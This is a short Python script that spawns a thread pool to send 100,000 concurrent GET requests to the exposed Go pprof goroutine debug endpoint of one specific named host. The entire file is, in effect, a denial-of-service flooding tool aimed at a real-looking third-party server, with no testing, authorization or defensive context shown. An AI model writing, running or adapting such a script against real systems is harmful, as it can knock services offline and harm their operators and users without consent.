import concurrent.futures
import requests

# The URL you want to call
url = "https://sum.kentang.co.id:3001/debug/pprof/goroutine?debug=-1"

# Function to make a GET request to the URL
def make_request():
    try:
        response = requests.get(url, timeout=5)  # Timeout after 5 seconds if no response
        return response.status_code
    except requests.exceptions.RequestException as e:
        return f"Error: {e}"

# Main function to run with a configurable number of threads
def run_threads(num_threads):
    with concurrent.futures.ThreadPoolExecutor(max_workers=num_threads) as executor:
        futures = [executor.submit(make_request) for _ in range(num_threads)]
        for future in concurrent.futures.as_completed(futures):
            print(future.result())

if __name__ == "__main__":
    # Set the number of threads here
    num_threads = 100000
    run_threads(num_threads)
